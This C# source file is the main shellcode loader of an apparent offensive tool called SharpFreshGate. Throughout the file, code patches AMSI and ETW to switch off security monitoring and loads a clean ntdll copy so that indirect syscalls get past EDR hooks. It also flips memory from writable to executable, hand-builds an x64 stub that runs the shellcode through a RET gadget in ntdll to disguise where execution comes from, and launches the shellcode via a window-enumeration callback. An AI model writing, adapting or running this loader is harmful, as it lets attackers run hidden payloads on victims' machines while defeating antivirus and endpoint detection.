/**
 * ShellcodeLoader.cs - Main shellcode loader using FreshyCalls
 * 
 * This loader combines all components:
 * - AMSI/ETW bypass
 * - FreshyCalls: Clean ntdll from KnownDlls
 * - RW->RX memory transition
 * - RET gadget-based execution origin masking
 * - Callback-based execution
 */

using System;
using SharpFreshGate.Core;

namespace SharpFreshGate.Execution
{
    public class ShellcodeLoader : IDisposable
    {
        private MemoryManager _memoryManager;
        private IntPtr _retGadget = IntPtr.Zero;
        private IntPtr _shellcodeAddr = IntPtr.Zero;
        private IntPtr _stubAddr = IntPtr.Zero;
        private bool _disposed = false;

        private const int STUB_SIZE = 23;  // Size of our setup stub
        private const int NOP_SLED_SIZE = 16;
        private const string TARGET_MODULE = "ntdll.dll";

        /// <summary>
        /// Configuration options for the loader
        /// </summary>
        public class LoaderConfig
        {
            public bool BypassAmsi { get; set; } = true;
            public bool BypassEtw { get; set; } = true;
            public ExecutionMethod ExecutionMethod { get; set; } = ExecutionMethod.EnumWindows;
            public bool UseRetGadget { get; set; } = true;
            public bool AddNopSled { get; set; } = true;
            public bool UseIndirectSyscalls { get; set; } = true;  // FreshyCalls
        }

        public ShellcodeLoader()
        {
            // Will be initialized based on config
            _memoryManager = null;
        }

        /// <summary>
        /// Loads and executes shellcode with all protections enabled
        /// </summary>
        public bool Execute(byte[] shellcode, LoaderConfig config = null)
        {
            config = config ?? new LoaderConfig();

            Logger.Info("SharpFreshGate Loader Starting...");
            Logger.Info($"Configuration: IndirectSyscalls={config.UseIndirectSyscalls}, RetGadget={config.UseRetGadget}");

            // Step 1: Initialize bypasses
            if (config.BypassAmsi || config.BypassEtw)
            {
                Logger.Info("Initializing security bypasses...");
                if (config.BypassAmsi)
                    AmsiEtwBypass.PatchAmsi();
                if (config.BypassEtw)
                    AmsiEtwBypass.PatchEtw();
            }

            // Step 2: Initialize FreshyCalls for indirect syscalls
            if (config.UseIndirectSyscalls)
            {
                Logger.Info("Initializing FreshyCalls (loading clean ntdll from KnownDlls)...");
                if (!SyscallResolver.Initialize())
                {
                    Logger.Warning("FreshyCalls initialization failed. Falling back to standard API.");
                    config.UseIndirectSyscalls = false;
                }
                else
                {
                    Logger.Success("FreshyCalls initialized - syscalls will bypass user-mode hooks");
                    
                    // Initialize the indirect syscall executor
                    if (!IndirectSyscall.Initialize())
                    {
                        Logger.Warning("Indirect syscall executor init failed. Falling back.");
                        config.UseIndirectSyscalls = false;
                    }
                }
            }

            // Create memory manager with appropriate mode
            _memoryManager = new MemoryManager(config.UseIndirectSyscalls);

            // Step 3: Find RET gadget if enabled
            if (config.UseRetGadget)
            {
                Logger.Info($"Looking for RET gadget in {TARGET_MODULE}...");
                _retGadget = PEParser.FindRetGadget(TARGET_MODULE);
                if (_retGadget == IntPtr.Zero)
                {
                    Logger.Error("Failed to find RET gadget. Falling back to direct execution.");
                    config.UseRetGadget = false;
                }
                else
                {
                    Logger.Success($"Found RET gadget at 0x{_retGadget.ToString("X")}");
                }
            }

            // Step 4: Prepare shellcode with NOP sled if enabled
            byte[] preparedShellcode = config.AddNopSled ? AddNopSled(shellcode) : shellcode;

            // Step 5: Calculate required memory size
            int totalSize = config.UseRetGadget ? (STUB_SIZE + preparedShellcode.Length) : preparedShellcode.Length;
            Logger.Info($"Total allocation size: {totalSize} bytes");

            // Step 6: Allocate memory via indirect syscall (NtAllocateVirtualMemory)
            if (!_memoryManager.Allocate((uint)totalSize))
            {
                Logger.Error("Memory allocation failed");
                return false;
            }

            // Step 6: Set up addresses
            if (config.UseRetGadget)
            {
                _stubAddr = _memoryManager.Address;
                _shellcodeAddr = IntPtr.Add(_memoryManager.Address, STUB_SIZE);
            }
            else
            {
                _stubAddr = IntPtr.Zero;
                _shellcodeAddr = _memoryManager.Address;
            }

            Logger.DebugAddress("Stub address", _stubAddr);
            Logger.DebugAddress("Shellcode address", _shellcodeAddr);

            // Step 7: Generate and write stub (if using RET gadget)
            if (config.UseRetGadget)
            {
                byte[] stub = GenerateStub(_retGadget, _shellcodeAddr);
                if (stub == null)
                {
                    Logger.Error("Failed to generate stub");
                    return false;
                }

                if (!_memoryManager.Write(stub, 0))
                {
                    Logger.Error("Failed to write stub");
                    return false;
                }
            }

            // Step 8: Write shellcode
            int shellcodeOffset = config.UseRetGadget ? STUB_SIZE : 0;
            if (!_memoryManager.Write(preparedShellcode, shellcodeOffset))
            {
                Logger.Error("Failed to write shellcode");
                return false;
            }

            // Step 9: Change memory to executable (RW -> RX)
            if (!_memoryManager.MakeExecutable())
            {
                Logger.Error("Failed to make memory executable");
                return false;
            }

            Logger.Info("Memory setup complete. Initiating execution...");

            // Step 10: Execute
            IntPtr executionAddress = config.UseRetGadget ? _stubAddr : _shellcodeAddr;

            if (config.UseRetGadget)
            {
                Logger.Info("Execution flow:");
                Logger.Info($"  1. Callback/Thread starts at stub (0x{_stubAddr.ToString("X")})");
                Logger.Info($"  2. Stub pushes shellcode address (0x{_shellcodeAddr.ToString("X")})");
                Logger.Info($"  3. Stub jumps to RET gadget (0x{_retGadget.ToString("X")} in {TARGET_MODULE})");
                Logger.Info("  4. RET pops shellcode address into RIP");
                Logger.Info("  5. Shellcode executes");
            }

            bool result = CallbackExecutor.Execute(executionAddress, config.ExecutionMethod);

            if (result)
            {
                Logger.Success("Execution completed successfully");
            }
            else
            {
                Logger.Error("Execution failed");
            }

            return result;
        }

        /// <summary>
        /// Generates the setup stub that pushes shellcode address and jumps to RET gadget
        /// </summary>
        private byte[] GenerateStub(IntPtr retGadgetAddr, IntPtr shellcodeAddr)
        {
            Logger.Info("Generating RET gadget stub...");

            // x64 Assembly:
            // mov rax, <shellcodeAddr>  ; 48 B8 XX XX XX XX XX XX XX XX (10 bytes)
            // push rax                  ; 50                           (1 byte)
            // mov rax, <retGadgetAddr>  ; 48 B8 YY YY YY YY YY YY YY YY (10 bytes)
            // jmp rax                   ; FF E0                        (2 bytes)
            // Total: 23 bytes

            byte[] stub = new byte[STUB_SIZE];
            int offset = 0;

            try
            {
                // mov rax, shellcodeAddr
                stub[offset++] = 0x48; // REX.W
                stub[offset++] = 0xB8; // MOV RAX
                BitConverter.GetBytes(shellcodeAddr.ToInt64()).CopyTo(stub, offset);
                offset += 8;

                // push rax
                stub[offset++] = 0x50;

                // mov rax, retGadgetAddr
                stub[offset++] = 0x48;
                stub[offset++] = 0xB8;
                BitConverter.GetBytes(retGadgetAddr.ToInt64()).CopyTo(stub, offset);
                offset += 8;

                // jmp rax
                stub[offset++] = 0xFF;
                stub[offset++] = 0xE0;

                if (offset != STUB_SIZE)
                {
                    Logger.Error($"Stub size mismatch: {offset} vs expected {STUB_SIZE}");
                    return null;
                }

                Logger.DebugBytes("Generated stub", stub);
                return stub;
            }
            catch (Exception ex)
            {
                Logger.Error($"Stub generation failed: {ex.Message}");
                return null;
            }
        }

        /// <summary>
        /// Adds NOP sled to shellcode
        /// </summary>
        private byte[] AddNopSled(byte[] shellcode)
        {
            byte[] result = new byte[NOP_SLED_SIZE + shellcode.Length];

            for (int i = 0; i < NOP_SLED_SIZE; i++)
            {
                result[i] = 0x90;
            }

            Array.Copy(shellcode, 0, result, NOP_SLED_SIZE, shellcode.Length);
            Logger.Info($"Added {NOP_SLED_SIZE}-byte NOP sled");

            return result;
        }

        public void Dispose()
        {
            if (!_disposed)
            {
                _memoryManager?.Dispose();
                _disposed = true;
            }
        }
    }
}
